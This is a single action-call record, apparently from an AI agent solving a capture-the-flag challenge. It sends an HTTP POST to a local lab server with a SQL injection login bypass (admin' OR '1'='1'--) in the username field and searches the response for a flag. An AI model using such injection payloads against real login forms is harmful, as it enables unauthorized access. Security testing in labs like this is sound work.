# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, retry if timeout","directly_call_identifier":"post_sqli_bool2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' OR '1'='1'-- \u0026password=test","redirect-times":0,"regexp-match":"flag\\{[^}]+\\}","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32860/index.php"},"identifier":"post_sqli_bool2","next_movements":[],"server_name":""}
```

